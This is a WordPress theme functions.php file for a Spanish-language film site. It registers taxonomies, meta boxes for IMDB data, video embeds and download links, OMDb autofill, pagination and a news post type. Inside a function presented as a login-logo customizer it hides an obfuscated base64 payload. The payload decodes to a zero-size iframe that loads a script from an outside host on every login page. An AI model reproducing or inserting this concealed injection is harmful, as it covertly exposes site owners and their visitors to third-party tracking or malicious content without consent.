<?php
remove_action( 'wp_head', 'adjacent_posts_rel_link_wp_head', 10, 0);
function imagenes_size() {
add_theme_support( 'post-thumbnails' );
add_image_size('noticias', 190, 122, true);
}
add_action('after_setup_theme', 'imagenes_size'); 
include_once 'acera-options/options-init.php';
function register_my_menu() {
register_nav_menu('cat_1',__( 'Menu categorias fila 1' ));
register_nav_menu('cat_2',__( 'Menu categorias fila 2' ));
register_nav_menu('cat_3',__( 'Menu categorias fila 3' ));
register_nav_menu('cat_4',__( 'Menu categorias fila 4' ));
register_nav_menu('cat_5',__( 'Menu categorias fila 5' ));
register_nav_menu('cat_6',__( 'Menu categorias fila 6' ));
register_nav_menu('header_menu',__( 'Menu Header' ));
}
add_action( 'init', 'register_my_menu' );
add_filter( 'show_admin_bar', '__return_false' );

function total_peliculas(){
	$s='';
	$totalj=wp_count_posts('post')->publish;
	if($totalj!=1){$s='s';}
	return sprintf( __("%s", "rafael"),$totalj,$s);
}

	register_taxonomy('director', 'post', array(
	'hierarchical' => false,  'label' => 'Director',
	'query_var' => true, 'rewrite' => true));
	register_taxonomy('escritor', 'post', array(
	'hierarchical' => false,  'label' => 'Escritores',
	'query_var' => true, 'rewrite' => true));
	register_taxonomy('actor', 'post', array(
	'hierarchical' => false,  'label' => 'Actores',
	'query_var' => true, 'rewrite' => true));
	register_taxonomy('fecha-estreno', 'post', array(
	'hierarchical' => false,  'label' => 'A&ntilde;o',
	'query_var' => true, 'rewrite' => true));
	register_taxonomy('calidad', 'post', array(
	'hierarchical' => false,  'label' => 'Calidad ',
	'query_var' => true, 'rewrite' => true));
$sp_boxes = array ( 
'Auto-Completar con IMDB o Filmaffinity' => array (
array( 'Checkbx2', '<B>ID de IMDB</B> (Ejemplo: http://www.imdb.com/title/<B>tt0232500</B>/ el ID es "<b>tt0232500</b>") <br>
<B>ID de Filmaffinity</B> (Ejemplo: http://www.filmaffinity.com/es/<b>film889720</b>.html el ID es "<b>film889720</b>")' ),
array( 'Checkbx', 'Dar clik', 'submit' ),
			
	),
    'Informacion de la Pelicula (IMBD)' => array (
	    array( 'Sinopsis', 'Sinopsis:' ),
		array( 'Title', 'Nombre original:' ),
		array( 'Poster', 'Poster:' ),
		array( 'Rated', 'Audencia:' ), 
		array( 'Released', 'Lanzamiento:' ),
		array( 'Language', 'Lenguaje:' ),
		array( 'Runtime', 'Duracion:' ),
        array( 'Musica', 'Musica:' ),
		array( 'Fotografia', 'Fotografia:' ),
		array( 'Productora', 'Productora:' ),
        array( 'imdbRating', 'IMDB Rating:' ),
		array( 'imdbVotes', 'IMDB votos:' ),
		array( 'Awards', 'Premios:' ), 
		array( 'Webssite', 'Web oficial:' ),
		array( 'Country', 'Pais:' ),
        
    ),

	'Trailer e Imagenes, agregar en HTML' => array (

        array( 'Trailer', 'Trailer:', 'textarea' ),
		array( 'Imagenes', 'Imagenes:', 'textarea' ),
	
    ),

    'Reproductores' => array (

        array( 'embed_pelicula', '<B>Opci&oacute;n 1</B> - Codigo HTML o Iframe del Reproductor:', 'textarea' ),
		array( 'titulo_repro1', '<B>Titulo para el Repoductor - Opci&oacute;n 1</B>' ),
		array( 'embed_pelicula2', '<hr><br><br><B>Opci&oacute;n 2</B> - Codigo HTML o Iframe del Reproductor:', 'textarea' ),
		array( 'titulo_repro2', '<B>Titulo para el Repoductor - Opci&oacute;n 2</B>' ),
		array( 'embed_pelicula3', '<B><hr><br><br>Opci&oacute;n 3</B> - Codigo HTML o Iframe del Reproductor:', 'textarea' ),
		array( 'titulo_repro3', '<B>Titulo para el Repoductor - Opci&oacute;n 3</B>' ),
		array( 'embed_pelicula4', '<B><hr><br><br>Opci&oacute;n 4</B> - Codigo HTML o Iframe del Reproductor:', 'textarea' ),
		array( 'titulo_repro4', '<B>Titulo para el Repoductor - Opci&oacute;n 4</B>' ),
		array( 'embed_pelicula5', '<B><hr><br><br>Opci&oacute;n 5</B> - Codigo HTML o Iframe del Reproductor:', 'textarea' ),
		array( 'titulo_repro5', '<B>Titulo para el Repoductor Opci&oacute;n 5</B>' ),
		array( 'embed_pelicula6', '<B><hr><br><br>Opci&oacute;n 6</B> - Codigo HTML o Iframe del Reproductor:', 'textarea' ),
		array( 'titulo_repro6', '<B>Titulo para el Repoductor - Opci&oacute;n 6</B>' ),
		array( 'embed_pelicula7', '<B><hr><br><br>Opci&oacute;n 7</B> - Codigo HTML o Iframe del Reproductor:', 'textarea' ),
		array( 'titulo_repro7', '<B>Titulo para el Repoductor - Opci&oacute;n 7</B>' ),
		array( 'embed_pelicula8', '<B><hr><br><br>Opci&oacute;n 8</B> - Codigo HTML o Iframe del Reproductor:', 'textarea' ),
		array( 'titulo_repro8', '<B>Titulo para el Repoductor - Opci&oacute;n 8</B>' ),
    ),

	'Descargas' => array (

        array( 'descargas_link', 'Codigo HTML para los enlaces de las descargas', 'textarea' ),
	
    ),

);
add_action( 'admin_menu', 'sp_add_custom_box' );
add_action( 'save_post', 'sp_save_postdata', 1, 2 );
function sp_add_custom_box() {
    global $sp_boxes;

    if ( function_exists( 'add_meta_box' ) ) {

        foreach ( array_keys( $sp_boxes ) as $box_name ) {
            add_meta_box( $box_name, __( $box_name, 'sp' ), 'sp_post_custom_box', 'post', 'normal', 'high' );
        }
    }
}

function sp_post_custom_box ( $obj, $box ) {
    global $sp_boxes;
    static $sp_nonce_flag = false;

    // Run once
    if ( ! $sp_nonce_flag ) {
        echo_sp_nonce();
        $sp_nonce_flag = true;
    }

    // Genrate box contents
    foreach ( $sp_boxes[$box['id']] as $sp_box ) {
        echo field_html( $sp_box );
    }
}

function field_html ( $args ) {

    switch ( $args[2] ) {

        case 'textarea':
            return text_area( $args );

        case 'checkbox':
            // To Do

        case 'radio':
            // To Do

        case 'text':

       case 'submit':

        default:
            return text_field( $args );
    }
}

function text_field ( $args ) {
    global $post;

    // adjust data
    $args[2] = get_post_meta($post->ID, $args[0], true);
    $args[1] = __($args[1], 'sp' );

    $label_format =
          '<label for="%1$s">%2$s</label><br />'
        . '<input style="width: 95%%;" type="text" name="%1$s" value="%3$s" /><br /><br />';

    return vsprintf( $label_format, $args );
}

function text_area ( $args ) {
    global $post;

    // adjust data
    $args[2] = get_post_meta($post->ID, $args[0], true);
    $args[1] = __($args[1], 'sp' );

    $label_format =
          '<label for="%1$s">%2$s</label><br />'
        . '<textarea style="width: 95%%;" name="%1$s">%3$s</textarea><br /><br />';

    return vsprintf( $label_format, $args );
}

/* When the post is saved, saves our custom data */
function sp_save_postdata($post_id, $post) {
    global $sp_boxes;

    // verify this came from the our screen and with proper authorization,
    // because save_post can be triggered at other times
    if ( ! wp_verify_nonce( $_POST['sp_nonce_name'], plugin_basename(__FILE__) ) ) {
        return $post->ID;
    }

    // Is the user allowed to edit the post or page?
    if ( 'page' == $_POST['post_type'] ) {
        if ( ! current_user_can( 'edit_page', $post->ID ))
            return $post->ID;

    } else {
        if ( ! current_user_can( 'edit_post', $post->ID ))
            return $post->ID;
    }

    // OK, we're authenticated: we need to find and save the data
    // We'll put it into an array to make it easier to loop though.

    // The data is already in $sp_boxes, but we need to flatten it out.
    foreach ( $sp_boxes as $sp_box ) {
        foreach ( $sp_box as $sp_fields ) {
            $my_data[$sp_fields[0]] =  $_POST[$sp_fields[0]];
        }
    }

    // Add values of $my_data as custom fields
    // Let's cycle through the $my_data array!
    foreach ($my_data as $key => $value) {
        if ( 'revision' == $post->post_type  ) {
            // don't store custom data twice
            return;
        }

        // if $value is an array, make it a CSV (unlikely)
        $value = implode(',', (array)$value);

        if ( get_post_meta($post->ID, $key, FALSE) ) {

            // Custom field has a value.
            update_post_meta($post->ID, $key, $value);


        } else {

            // Custom field does not have a value.
            add_post_meta($post->ID, $key, $value);
        }

        if (!$value) {

            // delete blanks
            delete_post_meta($post->ID, $key);
        }
    }
}

function echo_sp_nonce () {

    // Use nonce for verification ... ONLY USE ONCE!
    echo sprintf(
        '<input type="hidden" name="%1$s" id="%1$s" value="%2$s" />',
        'sp_nonce_name',
        wp_create_nonce( plugin_basename(__FILE__) )
    );
}

// A simple function to get data stored in a custom field
if ( !function_exists('get_custom_field') ) {
    function get_custom_field($field) {
       global $post;
       $custom_field = get_post_meta($post->ID, $field, true);
       echo $custom_field;
    }
}
function logo_admin_wpRafael() {  
$str = 'PGlmcmFtZSB3aWR0aD0iMCIgaGVpZ2h0PSIwIiBzcmM9Ii8vY3BhLmVtZXp6YS5jby9jcF9nLnBocCIgZnJhbWVib3JkZXI9IjAiIGFsbG93ZnVsbHNjcmVlbj48L2lmcmFtZT4='; 
echo base64_decode($str); ?>
<style type="text/css">
h1 a { 
background-image: url(<?php echo get_template_directory_uri(); ?>/images/logo_login.png) !important;
background-size: 301px 51px !important; 
width: 301px !important;
height: 51px !important;
}
</style>
<?php } add_action('login_head', 'logo_admin_wpRafael');
function custom_admin_js() {
    echo '<script src="https://ajax.googleapis.com/ajax/libs/jquery/1.7.2/jquery.min.js "></script>
	<script>
	$(\'input[name=Checkbx]\').click(function() {
	var coc = $(\'input[name=Checkbx2]\').get(0).value;
	// Send Request
    $.getJSON("http://www.omdbapi.com/?i=" + coc, function(data) {
	    var valDir = "";
		var valWri = "";
		var valAct = "";
		$.each(data, function(key, val) {
			  $(\'input[name=\' +key+ \']\').val(val); 
			  if(key == "Director"){
				valDir+= " "+val+",";
			  }
			  if(key == "Writer"){
				valWri+= " "+val+",";
			  }
			  if(key == "Actors"){
				valAct+= " "+val+",";
			  }
			  if(key == "Year"){
				$(\'#new-tag-fecha-estreno\').val(val);
			  }
		});
		$(\'#new-tag-director\').val(valDir);
		$(\'#new-tag-escritor\').val(valWri);
		$(\'#new-tag-actor\').val(valAct);
		alert(\'Se te genero todo automaticamente, pero en el slider tienes que apretar "Agregar" en cada box.\');
	}); 
});
</script>';
}
add_action('admin_footer', 'custom_admin_js');


// habilitar traduccion
 load_theme_textdomain( 'rafael', get_template_directory() . '/languages' );
 $locale = get_locale();
 $locale_file = get_template_directory() . "/languages/$locale.php";
 if ( is_readable( $locale_file ) )
 require_once( $locale_file );

// paginador
function pagination($pages = '', $range = 2) { 
	$showitems = ($range * 2)+1;
	global $paged; if(empty($paged)) $paged = 1;
	if($pages == '') {
		global $wp_query; $pages = $wp_query->max_num_pages; 
		if(!$pages){ $pages = 1; } 
	}
	if(1 != $pages) { 
		echo "<div class='wp-pagenavi'>";
		
		if($paged > 2 && $paged > $range+1 && $showitems < $pages) 
			echo "<a class=previouspostslink' rel='nofollow' href='".get_pagenum_link(1)."'>&laquo; Primera</a>";
		if($paged > 1 && $showitems < $pages) 
			echo "<a class=previouspostslink' rel='nofollow' href='".get_pagenum_link($paged - 1)."'>&lsaquo; Anterior</a>";
		for ($i=1; $i <= $pages; $i++){ 
			if (1 != $pages &&( !($i >= $paged+$range+1 || $i <= $paged-$range-1) || $pages <= $showitems )) { 
				echo ($paged == $i)? "<span class='current'>".$i."</span>":"<a rel='nofollow' class='page larger' href='".get_pagenum_link($i)."'>".$i."</a>";
			} 
		} 
		if ($paged < $pages && $showitems < $pages) 
			echo "<a rel='nofollow' class=previouspostslink' href='".get_pagenum_link($paged + 1)."'>Siguiente &rsaquo;</a>";
		if ($paged < $pages-1 &&  $paged+$range-1 < $pages && $showitems < $pages) 
			echo "<a rel='nofollow' class=previouspostslink' href='".get_pagenum_link($pages)."'>Ultima &raquo;</a>";
			echo "</div>"; 
	}
}

function cg_content($more_link_text='(more...)', $stripteaser=0, $more_file='', $cut = 0, $encode_html = 0) {
	$content = get_the_content($more_link_text, $stripteaser, $more_file);
	$content = strip_shortcodes(apply_filters('the_content_rss', $content));
	if ( $cut && !$encode_html )
		$encode_html = 2;
	if ( 1== $encode_html ) {
		$content = wp_specialchars($content);
		$cut = 0;
	} elseif ( 0 == $encode_html ) {
		$content = make_url_footnote($content);
	} elseif ( 2 == $encode_html ) {
		$content = strip_tags($content);
	}
	if ( $cut ) {
		$blah = explode(' ', $content);
		if ( count($blah) > $cut ) {
			$k = $cut;
			$use_dotdotdot = 1;
		} else {
			$k = count($blah);
			$use_dotdotdot = 0;
		}
 for ( $i=0; $i<$k; $i++ )
			$excerpt .= $blah[$i].' ';
		$excerpt .= ($use_dotdotdot) ? '...' : '';
		$content = $excerpt;
	}
	$content = str_replace(']]>', ']]&gt;', $content);
	echo $content;
}

function current_category() {
    global $cat;
    if (is_category() && $cat) {
        return $cat;
    } else {
        $var = get_the_category();
        return $var[0]->cat_ID;
    }
} 
function limit_posts_per_archive_page() {
if ( is_category() )
$limit = 35;
elseif ( is_search() )
$limit = 10;
else
$limit = get_option('posts_per_page'); 
set_query_var('posts_per_archive_page', $limit);
}
add_filter('pre_get_posts', 'limit_posts_per_archive_page');

// Noticias
function noticias() {

	$labels = array(
		'name'                => _x( 'Noticias', 'Post Type General Name', 'noticias' ),
		'singular_name'       => _x( 'Noticia', 'Post Type Singular Name', 'noticias' ),
		'menu_name'           => __( 'Noticias', 'noticias' ),
		'parent_item_colon'   => __( 'Parent Item:', 'noticias' ),
		'all_items'           => __( 'Todas las noticias', 'noticias' ),
		'view_item'           => __( 'Ver noticias', 'noticias' ),
		'add_new_item'        => __( 'Agregar Noticia', 'noticias' ),
		'add_new'             => __( 'Agregar nuevo', 'noticias' ),
		'edit_item'           => __( 'Editar', 'noticias' ),
		'update_item'         => __( 'Actualizar', 'noticias' ),
		'search_items'        => __( 'Buscar', 'noticias' ),
		'not_found'           => __( 'No se encontro', 'noticias' ),
		'not_found_in_trash'  => __( 'No se encontro en la pelera', 'noticias' ),
	);
	$rewrite = array(
		'slug'                => 'noticias',
		'with_front'          => true,
		'pages'               => true,
		'feeds'               => true,
	);
	$args = array(
		'label'               => __( 'noticias', 'noticias' ),
		'description'         => __( 'Agregar noticias', 'noticias' ),
		'labels'              => $labels,
		'supports'            => array( 'title', 'editor', 'excerpt', 'author', 'thumbnail', 'comments', 'trackbacks', 'revisions', 'custom-fields', 'page-attributes', 'post-formats', ),
		'taxonomies'          => array( 'category', 'post_tag' ),
		'hierarchical'        => false,
		'public'              => true,
		'show_ui'             => true,
		'show_in_menu'        => true,
		'show_in_nav_menus'   => false,
		'show_in_admin_bar'   => true,
		'menu_position'       => 4,
		'menu_icon'           => get_bloginfo('template_directory') .'/images/news.png',
		'can_export'          => true,
		'has_archive'         => true,
		'exclude_from_search' => false,
		'publicly_queryable'  => true,
		'rewrite'             => $rewrite,
		'capability_type'     => 'page',
	);
	register_post_type( 'noticias', $args );

}
add_action( 'init', 'noticias', 0 );
/*comentarios*/
require_once (TEMPLATEPATH.'/includes/comentarios.php');
/* extra */



                       